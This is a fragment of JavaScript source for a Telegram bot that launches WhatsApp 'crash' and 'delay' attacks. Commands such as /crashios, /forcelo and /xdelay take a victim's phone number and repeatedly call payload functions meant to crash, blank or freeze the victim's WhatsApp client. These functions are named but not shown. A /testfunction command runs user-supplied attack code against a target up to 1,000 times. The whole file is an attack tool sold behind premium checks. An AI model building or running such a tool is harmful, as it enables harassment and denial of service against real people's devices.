    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 130; i++) {
    await Abimzubreg(target);
    await sleep(400);
    await R8Abim(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Notif
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("crashios", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /crashios 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Crash Ios
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 51; i++) {
    await xndIOS(target);
    await sleep(400);
    await xndIOS(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Crash Ios
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("blankios", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /blankios 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Blank Clik Ios
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 51; i++) {
    await xndIOS(target);
    await sleep(400);
    await xndIOS(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Blank Clik Ios
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("forcelo", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /forcelo 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose By Maklo
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 100; i++) {
    await KartuPy(sock, target);
    await sleep(400);
    await KartuPy(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Forclose By Maklo
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("delaybulldo", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delaybulldo 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Bulldo
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 130; i++) {
    await balabala(sock, target);
    await sleep(400);
    await VenDelay(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Bulldo
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("blankv1", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /blankv1 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Blank Clik V1
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 80; i++) {
    await SixbBlank(sock, target);
    await sleep(400);
    await RFPKatalis(target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Blank Clik V1
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("xdelay", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /xdelay 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
  let mention = true;

  const processMessage = await ctx.telegram.sendPhoto(ctx.chat.id, vidthumbnail, {
    caption: `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Invis Hard
ﾒ.- Status: Process`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });

  const processMessageId = processMessage.message_id;

  for (let i = 0; i < 150; i++) {
    await Abimzubreg(target);
    await sleep(400);
    await invisibleSpam(sock, target);
    await sleep(1000);
  }

  await ctx.telegram.editMessageCaption(ctx.chat.id, processMessageId, undefined, `
<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Delay Invis Hard
ﾒ.- Status: Success`, {
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [[
        { text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }
      ]]
    }
  });
});

bot.command("testfunction", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    try {
      const args = ctx.message.text.split(" ")
      if (args.length < 3)
        return ctx.reply("🪧 ☇ Format: /testfunction 62××× 10 (reply function)")

      const q = args[1]
      const jumlah = Math.max(0, Math.min(parseInt(args[2]) || 1, 1000))
      if (isNaN(jumlah) || jumlah <= 0)
        return ctx.reply("❌ ☇ Jumlah harus angka")

      const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net"
      if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.text)
        return ctx.reply("❌ ☇ Reply dengan function")

      const processMsg = await ctx.telegram.sendPhoto(
        ctx.chat.id,
        { url: vidthumbnail },
        {
          caption: `<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Unknown Function
ﾒ.- Status: Process`,
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]
            ]
          }
        }
      )
      const processMessageId = processMsg.message_id

      const safeSock = createSafeSock(sock)
      const funcCode = ctx.message.reply_to_message.text
      const match = funcCode.match(/async function\s+(\w+)/)
      if (!match) return ctx.reply("❌ ☇ Function tidak valid")
      const funcName = match[1]

      const sandbox = {
        console,
        Buffer,
        sock: safeSock,
        target,
        sleep,
        generateWAMessageFromContent,
        generateForwardMessageContent,
        generateWAMessage,
        prepareWAMessageMedia,
        proto,
        jidDecode,
        areJidsSameUser
      }
      const context = vm.createContext(sandbox)

      const wrapper = `${funcCode}\n${funcName}`
      const fn = vm.runInContext(wrapper, context)

      for (let i = 0; i < jumlah; i++) {
        try {
          const arity = fn.length
          if (arity === 1) {
            await fn(target)
          } else if (arity === 2) {
            await fn(safeSock, target)
          } else {
            await fn(safeSock, target, true)
          }
        } catch (err) {}
        await sleep(200)
      }

      const finalText = `<blockquote><pre>⬡═―—⊱ ⎧ 𝐒𝐎𝐔𝐋 𝐄𝐋 𝐍𝐈𝐆𝐇𝐓 ⎭ ⊰―—═⬡</pre></blockquote>
ﾒ.- Target: ${q}
ﾒ.- Type: Unknown Function
ﾒ.- Status: Success`
      try {
        await ctx.telegram.editMessageCaption(
          ctx.chat.id,
          processMessageId,
          undefined,
          finalText,
          {
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]
              ]
            }
          }
        )
      } catch (e) {
        await ctx.replyWithPhoto(
          { url: vidthumbnail },
          {
            caption: finalText,
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "⌜ ﾒ ⌟ ☇ 𝐂𝐇𝐀𝐓 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}` }]
              ]
            }
          }
        )
      }
    } catch (err) {}
  }
)

//Tempat Function

//End Funct

bot.launch()
